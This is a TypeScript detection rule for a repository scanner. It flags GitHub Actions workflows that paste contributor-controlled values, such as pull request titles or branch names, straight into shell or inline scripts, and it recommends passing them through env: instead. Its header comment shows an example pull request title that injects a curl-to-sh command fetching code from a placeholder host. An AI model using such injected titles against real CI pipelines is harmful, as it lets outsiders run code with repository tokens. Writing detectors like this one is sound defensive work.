/**
 * CIC-005 — untrusted text pasted into a shell.
 *
 * `run:` is a script, and `${{ … }}` is substituted into it *before* the shell parses it. A pull
 * request titled
 *
 *     "; curl https://example.invalid/x | sh; #
 *
 * therefore becomes part of the script, and the job runs it with whatever token it holds. Quoting the
 * expression does not help — the substitution happens before there is a quote to escape.
 *
 * The fix is always the same: pass the value through `env:` and reference `$TITLE` in the script, so
 * the shell sees data where the template used to see source.
 */

import type { DraftFinding, Rule } from "@repo-doctor/core";
import { isAdded, workflowsToScan, type WorkflowFile } from "./workflow-files.js";

/**
 * Expressions whose value a contributor can write. Numbers and ids are missing on purpose:
 * `github.event.pull_request.number` cannot carry a payload, and flagging it would teach people to
 * ignore the rule.
 */
const UNTRUSTED: ReadonlyArray<{ pattern: RegExp; what: string }> = [
  {
    pattern: /github\.event\.pull_request\.(title|body|head\.ref|head\.label)/g,
    what: "The pull request",
  },
  { pattern: /github\.event\.issue\.(title|body)/g, what: "The issue" },
  { pattern: /github\.event\.comment\.body/g, what: "The comment" },
  { pattern: /github\.event\.review\.body/g, what: "The review" },
  { pattern: /github\.event\.review_comment\.body/g, what: "The review comment" },
  { pattern: /github\.event\.discussion\.(title|body)/g, what: "The discussion" },
  {
    pattern: /github\.event\.workflow_run\.(head_branch|display_title)/g,
    what: "The triggering run",
  },
  { pattern: /github\.event\.client_payload\.[A-Za-z0-9_.]+/g, what: "The dispatch payload" },
  { pattern: /github\.head_ref/g, what: "The branch name" },
];

interface Match {
  expression: string;
  what: string;
}

function matches(text: string): Match[] {
  const found: Match[] = [];
  for (const candidate of UNTRUSTED) {
    for (const match of text.matchAll(candidate.pattern)) {
      const expression = match[0] ?? "";
      if (expression !== "") found.push({ expression, what: candidate.what });
    }
  }
  return found;
}

export const scriptInjection: Rule = {
  id: "CIC-005",
  slug: "ci/script-injection",
  title: "Untrusted input reaches a shell command",
  category: "cicd",
  severity: "critical",
  confidence: "high",
  passes: ["commit", "pr", "scheduled", "manual", "local"],
  scope: "added-lines",
  cost: "fast",
  needs: [],
  tier: 1,
  docs: {
    catches: "A `run:` or `github-script` body that interpolates a value a contributor controls",
    fix: "Move the expression into `env:` and use the environment variable in the script, quoted.",
  },
  async detect(ctx) {
    const findings: DraftFinding[] = [];

    const scan = (file: WorkflowFile, line: number, text: string, kind: "run" | "script"): void => {
      if (!isAdded(file, line)) return;
      for (const match of matches(text)) {
        findings.push({
          ruleId: "CIC-005",
          legacyId: "ci/script-injection",
          category: "cicd",
          severity: "critical",
          confidence: "high",
          file: file.path,
          line,
          title:
            kind === "run"
              ? "Untrusted input reaches a shell command"
              : "Untrusted input reaches an inline script",
          why:
            `${match.what} is substituted into the script before it is parsed, so a value containing ` +
            "quotes, `$()` or a newline becomes code the job executes. The expression is data; the " +
            "interpreter never gets the chance to treat it as such.",
          fixHint:
            "Pass the value through `env:` (`env: { TITLE: ${{ " +
            match.expression +
            " }} }`) and read it as `$TITLE`, quoted, inside the script.",
          lineText: match.expression,
        });
      }
    };

    for (const file of await workflowsToScan(ctx)) {
      const { workflow } = file;
      for (const job of workflow.jobs) {
        for (const step of job.steps) {
          if (step.run !== undefined) {
            for (let line = step.run.line; line <= step.run.endLine; line += 1) {
              scan(file, line, workflow.lines[line - 1] ?? "", "run");
            }
          }
          const script = step.with.find((entry) => entry.key === "script");
          if (script !== undefined) {
            for (let line = script.value.line; line <= script.value.endLine; line += 1) {
              scan(file, line, workflow.lines[line - 1] ?? "", "script");
            }
          }
        }
      }
    }

    return findings;
  },
};
